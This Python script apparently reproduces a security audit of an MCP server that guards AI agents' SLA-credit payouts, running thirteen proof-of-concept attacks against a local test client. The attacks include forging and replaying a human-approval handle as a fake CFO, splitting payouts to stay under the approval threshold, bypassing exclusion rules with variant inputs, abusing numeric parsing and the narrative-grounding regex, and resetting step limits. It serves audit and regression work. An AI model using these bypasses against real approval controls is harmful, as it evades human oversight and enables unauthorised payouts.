"""Reproduce the findings of docs/security/AUDIT-2026-12.md against commit 74381a6.

Every block below runs one proof-of-concept (P1..P13 plus the schema-gap probes) and prints
the observed behavior. The blocks are labeled with the PoC id and the finding they prove.

This script is expected to show the VULNERABLE behavior ONLY on the audited commit 74381a6.
It will stop working once the fixes for C3 and C4 change the tool contract (tool names,
arguments and the approval flow). From then on, the regression tests in tests/security/ are
the durable check; this script is kept only as a historical reproduction.

Usage:
    uv run --locked python docs/security/poc/reproduce_findings.py
"""

import json
import secrets
from typing import ClassVar

from fastapi.testclient import TestClient
from mcp.shared.inbound import encode_header_value
from pydantic import SecretStr

from ast_mcp_guard.engine.errors import GuardEngineError
from ast_mcp_guard.engine.numeric_verifier import GroundedNumericVerifier
from ast_mcp_guard.mcp.config import MCPServerConfig
from ast_mcp_guard.mcp.server import create_app
from ast_mcp_guard.mcp.step_limiter import StepLimiter


class Wire:
    """Helpers that build MCP 2026-07-28 requests and summarize responses."""

    META: ClassVar[dict[str, object]] = {
        "io.modelcontextprotocol/protocolVersion": "2026-07-28",
        "io.modelcontextprotocol/clientCapabilities": {},
    }
    SUMMARY_KEYS: ClassVar[tuple[str, ...]] = (
        "outcome",
        "executed",
        "net_credit_usd",
        "approval_verified",
        "approver_id",
        "matched_rule_id",
        "error_code",
        "message",
    )

    @classmethod
    def headers(
        cls, name: str = "evaluate_sla_credit", origin: str | None = None
    ) -> dict[str, str]:
        """Return the routing headers a conforming client sends."""
        headers = {
            "Accept": "application/json, text/event-stream",
            "MCP-Protocol-Version": "2026-07-28",
            "Mcp-Method": "tools/call",
            "Mcp-Name": encode_header_value(name),
        }
        if origin:
            headers["Origin"] = origin
        return headers

    @classmethod
    def call(
        cls,
        client: TestClient,
        args: dict[str, object],
        rid: int = 1,
        name: str = "evaluate_sla_credit",
        request_state: str | None = None,
        input_responses: dict[str, object] | None = None,
        origin: str | None = None,
    ) -> tuple[int, object]:
        """POST a tools/call request and return (status, parsed JSON or text excerpt)."""
        params: dict[str, object] = {"name": name, "arguments": args, "_meta": cls.META}
        if request_state is not None:
            params["requestState"] = request_state
        if input_responses is not None:
            params["inputResponses"] = input_responses
        body = {"jsonrpc": "2.0", "id": rid, "method": "tools/call", "params": params}
        response = client.post("/mcp", headers=cls.headers(name, origin), json=body)
        try:
            return response.status_code, response.json()
        except ValueError:
            return response.status_code, response.text[:300]

    @staticmethod
    def base_args(trace: str, **overrides: object) -> dict[str, object]:
        """Return a valid evaluate_sla_credit argument set, with optional overrides."""
        args: dict[str, object] = {
            "trace_id": trace,
            "incident_verified": True,
            "outage_cause": "regional_network_failure",
            "account_status": "active",
            "claim_age_days": 1,
            "service_tier": "enterprise_standard",
            "monthly_invoice_usd": "10000.00",
            "observed_uptime_pct": "99.50",
        }
        args.update(overrides)
        return args

    @classmethod
    def summarize(cls, resp: tuple[int, object]) -> object:
        """Reduce a response to (status, resultType, selected structuredContent keys)."""
        status, js = resp
        if isinstance(js, dict) and "result" in js:
            result = js["result"]
            structured = result.get("structuredContent") or {}
            return (
                status,
                result.get("resultType"),
                {key: structured.get(key) for key in cls.SUMMARY_KEYS},
            )
        return status, js

    @classmethod
    def post_raw(cls, client: TestClient, raw: str, name: str = "evaluate_sla_credit") -> str:
        """POST a hand-built JSON body and return 'status excerpt'."""
        headers = {**cls.headers(name), "Content-Type": "application/json"}
        response = client.post("/mcp", headers=headers, content=raw.encode())
        try:
            text = str(response.json())[:200]
        except ValueError:
            text = response.text[:200]
        return f"{response.status_code} {text}"


def new_app() -> object:
    """Create the app with production defaults and a random HMAC secret."""
    config = MCPServerConfig(hmac_secret=SecretStr(secrets.token_hex(32)))
    return create_app(config)


def poc_p1_p2_approval(client: TestClient) -> None:
    """P1 [C1] agent self-approval; P2 [C2] replay of the approved handle."""
    print("== P1 [C1] agent self-approval (no Origin, no auth) ==")
    args = Wire.base_args("t-self-approve")
    round1 = Wire.call(client, args)
    handle = round1[1]["result"]["requestState"]
    print("round 1:", round1[0], round1[1]["result"]["resultType"])
    forged = {
        "finops_human_approval": {
            "action": "accept",
            "content": {
                "approved": True,
                "approver_id": "fake-cfo",
                "approval_handle": handle,
            },
        }
    }
    print(
        "round 2:",
        Wire.summarize(Wire.call(client, args, 2, request_state=handle, input_responses=forged)),
    )
    print("== P2 [C2] replay of the same approved handle ==")
    for i in range(3):
        resp = Wire.call(client, args, 3 + i, request_state=handle, input_responses=forged)
        print(f"replay {i}:", Wire.summarize(resp))


def poc_p3_salami(client: TestClient) -> None:
    """P3 [C2/C3] salami: exactly 500.00 with no HITL, fresh trace_id each time."""
    print("== P3 [C2/C3] salami: 500.00 exactly, no HITL, new trace_id every call ==")
    for i in range(3):
        args = Wire.base_args(
            f"salami-{i}", monthly_invoice_usd="5000.00", prior_credits_applied_usd="0"
        )
        print(Wire.summarize(Wire.call(client, args, 10 + i)))


def poc_p4_cause_variants(client: TestClient) -> None:
    """P4 [H1] exclusion bypass through outage_cause variants."""
    print("== P4 [H1] exclusion bypass via outage_cause variants ==")
    causes = (
        "Scheduled_Maintenance",
        "scheduled_maintenance ",
        "planned_maintenance",
        "scheduled\u2011maintenance",
    )
    for i, cause in enumerate(causes):
        args = Wire.base_args(f"cause-{i}", outage_cause=cause, monthly_invoice_usd="1000")
        print(repr(cause), Wire.summarize(Wire.call(client, args, 20)))


def poc_p5_magnitudes(client: TestClient) -> None:
    """P5 [M1] extreme magnitudes (InvalidOperation / Overflow not caught)."""
    print("== P5 [M1] extreme magnitudes (InvalidOperation/Overflow not caught) ==")
    for inv in ("1e40", "1E+999999", "100000000000000000000000000000000"):
        args = Wire.base_args(f"big-{len(inv)}-{inv[-3:]}", monthly_invoice_usd=inv)
        print(inv, Wire.summarize(Wire.call(client, args, 30)))
    args = Wire.base_args("big-uptime", observed_uptime_pct="1e40")
    print("uptime 1e40", Wire.summarize(Wire.call(client, args, 31)))


def poc_p6_non_ascii_handle(client: TestClient) -> None:
    """P6 [M2] non-ASCII approval handle reaching compare_digest (supersedes the old P6)."""
    print("== P6 [M2] non-ASCII handle with inputResponses -> TypeError in compare_digest ==")
    args = Wire.base_args("t-na", outage_cause="x", monthly_invoice_usd="10000.00")
    cases = (
        ("amg_v1.x.\u00e9", "amg_v1.x.\u00e9"),
        ("amg_v1.x.y", "amg_v1.x.\u00e9"),
    )
    for request_state, handle in cases:
        input_responses = {
            "finops_human_approval": {
                "action": "accept",
                "content": {
                    "approved": True,
                    "approver_id": "a",
                    "approval_handle": handle,
                },
            }
        }
        params = {
            "name": "evaluate_sla_credit",
            "arguments": args,
            "_meta": Wire.META,
            "requestState": request_state,
            "inputResponses": input_responses,
        }
        body = {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": params}
        response = client.post("/mcp", headers=Wire.headers(), json=body)
        print(response.status_code, response.text[:200])


def poc_p7_origin(client: TestClient) -> None:
    """P7 [C4] a missing Origin is accepted; only a foreign Origin is rejected."""
    print("== P7 [C4] missing Origin accepted, external Origin rejected ==")
    args = Wire.base_args("t-noorigin", monthly_invoice_usd="100")
    print("no Origin:", Wire.call(client, args, 50)[0])
    args = Wire.base_args("t-evil", monthly_invoice_usd="100")
    print("Origin evil:", Wire.call(client, args, 51, origin="https://evil.example")[0])


def poc_p8_p9_parser(client: TestClient) -> None:
    """P8 [info] duplicate JSON keys (no differential); P9 [info] NaN literal on the wire."""
    print("== P8 [info] duplicate JSON keys (parser differential) ==")
    raw = (
        '{"jsonrpc":"2.0","id":60,"method":"tools/call","params":{"name":"verify_sla_calculation",'
        '"name":"evaluate_sla_credit","arguments":'
        + json.dumps(Wire.base_args("t-dup"))
        + ',"_meta":'
        + json.dumps(Wire.META)
        + "}}"
    )
    print(Wire.post_raw(client, raw))
    print("== P9 [info] NaN literal on the wire ==")
    raw = (
        '{"jsonrpc":"2.0","id":61,"method":"tools/call","params":{"name":"evaluate_sla_credit",'
        '"arguments":'
        + json.dumps(Wire.base_args("t-nan"))[:-1]
        + ',"claimed_credit_usd":NaN}'
        + ',"_meta":'
        + json.dumps(Wire.META)
        + "}}"
    )
    print(Wire.post_raw(client, raw))


def poc_p10_client_chosen_tolerance(client: TestClient) -> None:
    """P10 [M5] verify_sla_calculation with client-chosen tolerance and threshold."""
    print("== P10 [M5] verify_sla_calculation with client-chosen tolerance and threshold ==")
    args = {
        "trace_id": "t-tol",
        "monthly_invoice_usd": "10000",
        "committed_sla_pct": "99.95",
        "tier_credit_rate_pct": "10",
        "max_monthly_cap_pct": "25",
        "observed_uptime_pct": "99.5",
        "claimed_credit_usd": "999999",
        "tolerance_usd": "1000000",
        "approval_threshold_usd": "1000000",
    }
    status, js = Wire.call(client, args, 70, name="verify_sla_calculation")
    structured = js["result"]["structuredContent"]
    keys = ("net_credit_usd", "claimed_credit_verified_usd", "requires_human_approval")
    print(status, {key: structured.get(key) for key in keys})


def poc_p11_step_limiter() -> None:
    """P11 [H3] StepLimiter budget reset through LRU eviction."""
    print("== P11 [H3] StepLimiter: rotation and LRU eviction ==")
    limiter = StepLimiter(max_steps=5, max_tracked_traces=3)
    for _ in range(5):
        limiter.record_step("victim")
    for i in range(3):
        limiter.record_step(f"junk-{i}")
    print("budget of 'victim' after eviction:", limiter.get_step_count("victim"), "(was 5)")


def poc_p12_permissive_decimal() -> None:
    """P12 [M3] permissive Decimal parsing."""
    print("== P12 [M3] permissive Decimal parsing ==")
    for raw in ("\u0665\u0660\u0660", "1_000", " 500 ", "+5e2", "\uff15\uff10\uff10"):
        try:
            parsed = GroundedNumericVerifier.parse_strict_decimal(raw, "x")
        except GuardEngineError as exc:
            print(repr(raw), "->", type(exc).__name__)
        else:
            print(repr(raw), "->", parsed)


def poc_p13_narrative_grounding() -> None:
    """P13 [M6] narrative grounding regex bypasses (all should FAIL and instead pass)."""
    print("== P13 [M6] narrative grounding regex bypass (all should FAIL and pass) ==")
    verifier = GroundedNumericVerifier()
    grounded = ["200.00"]
    narratives = (
        "Refund of **600.00 USD** approved",
        "Total: 600USD",
        "credit:600",
        "Refund \u20ac600",
        "Refund `600`",
        "Refund \u2212600",
        "Refund of 6e2 dollars",
        "six hundred dollars",
        'Refund "600"',
        "Refund ~600",
        "600/month",
    )
    bypasses = 0
    for narrative in narratives:
        try:
            out = verifier.verify_narrative_grounding(narrative, grounded)
        except GuardEngineError as exc:
            print("blocked:", repr(narrative), type(exc).__name__)
        else:
            bypasses += 1
            print("PASSES (bypass):", repr(narrative), out)
    print(f"P13 bypasses: {bypasses}/{len(narratives)}")


def poc_schema_gaps() -> None:
    """Schema gaps [C3/M4]: negative age, extra keys, zero uptime, undeclared fields."""
    print("== Schema gaps [C3/M4] input contract of evaluate_sla_credit ==")
    common = {"outage_cause": "x", "monthly_invoice_usd": "1000.00"}
    cases = (
        ("neg-age", Wire.base_args("neg-age", **common, claim_age_days=-400)),
        (
            "extra-key",
            Wire.base_args("extra-key", **common, is_admin=True, goodwill_bonus_usd="9999"),
        ),
        ("uptime-0", Wire.base_args("uptime-0", **common, observed_uptime_pct="0")),
        ("dup-meta", Wire.base_args("dup-meta", **common)),
    )
    keys = ("outcome", "executed", "net_credit_usd", "matched_tier_id")
    with TestClient(new_app(), raise_server_exceptions=False) as client:
        for label, args in cases:
            body = {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": {"name": "evaluate_sla_credit", "arguments": args, "_meta": Wire.META},
            }
            response = client.post("/mcp", headers=Wire.headers(), json=body).json()
            structured = response.get("result", {}).get("structuredContent", response)
            if isinstance(structured, dict):
                print(label, {key: structured.get(key) for key in keys})
            else:
                print(label, structured)


def main() -> int:
    """Run every proof-of-concept and print the observed behavior."""
    with TestClient(new_app()) as client:
        poc_p1_p2_approval(client)
        poc_p3_salami(client)
        poc_p4_cause_variants(client)
        poc_p5_magnitudes(client)
        poc_p6_non_ascii_handle(client)
        poc_p7_origin(client)
        poc_p8_p9_parser(client)
        poc_p10_client_chosen_tolerance(client)
    poc_p11_step_limiter()
    poc_p12_permissive_decimal()
    poc_p13_narrative_grounding()
    poc_schema_gaps()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
